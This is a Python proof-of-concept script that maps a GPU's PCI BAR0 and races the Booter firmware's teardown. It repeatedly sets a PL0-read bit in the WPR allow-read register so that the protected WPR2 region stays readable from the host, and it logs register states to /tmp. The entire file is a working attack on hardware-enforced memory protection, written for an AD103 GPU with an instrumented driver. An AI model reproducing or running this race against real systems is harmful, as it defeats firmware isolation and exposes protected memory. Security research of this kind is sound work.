#!/usr/bin/env python3
"""Race Booter teardown and leave WPR2 readable by host PL0.

Run only with the instrumented AD103 driver that first opens WPR_CFG_PLM.
The loop starts before GPU initialization, so locked-state writes simply
bounce until the privileged Booter operation has opened the mask.
"""

import argparse
import mmap
import struct
import time


BAR0 = "/sys/bus/pci/devices/0000:00:07.0/resource0"
WPR_CFG_PLM = 0x001FA7CC
WPR_ALLOW_READ = 0x001FA814
WPR2_ADDR_LO = 0x001FA824
WPR2_ADDR_HI = 0x001FA828
WPR2_PL0_READ = 0x00000100


def rd32(mm: mmap.mmap, offset: int) -> int:
    return struct.unpack_from("<I", mm, offset)[0]


def wr32(mm: mmap.mmap, offset: int, value: int) -> None:
    struct.pack_into("<I", mm, offset, value & 0xFFFFFFFF)


def main() -> None:
    parser = argparse.ArgumentParser()
    parser.add_argument("--seconds", type=float, default=15.0)
    parser.add_argument("--log", default="/tmp/wpr-allow-racer.log")
    args = parser.parse_args()

    deadline = time.monotonic() + args.seconds
    last = None
    writes = 0
    with open(BAR0, "r+b", buffering=0) as bar, open(args.log, "w") as log:
        mm = mmap.mmap(bar.fileno(), 0x1000000, access=mmap.ACCESS_WRITE)
        while time.monotonic() < deadline:
            before = rd32(mm, WPR_ALLOW_READ)
            wr32(mm, WPR_ALLOW_READ, before | WPR2_PL0_READ)
            after = rd32(mm, WPR_ALLOW_READ)
            writes += 1
            state = (
                rd32(mm, WPR_CFG_PLM),
                before,
                after,
                rd32(mm, WPR2_ADDR_LO),
                rd32(mm, WPR2_ADDR_HI),
            )
            if state != last:
                log.write(
                    f"t={time.monotonic():.9f} cfg={state[0]:08x} "
                    f"allow={state[1]:08x}->{state[2]:08x} "
                    f"wpr2={state[3]:08x}/{state[4]:08x}\n"
                )
                log.flush()
                last = state
        log.write(f"writes={writes}\n")
        log.flush()


if __name__ == "__main__":
    main()
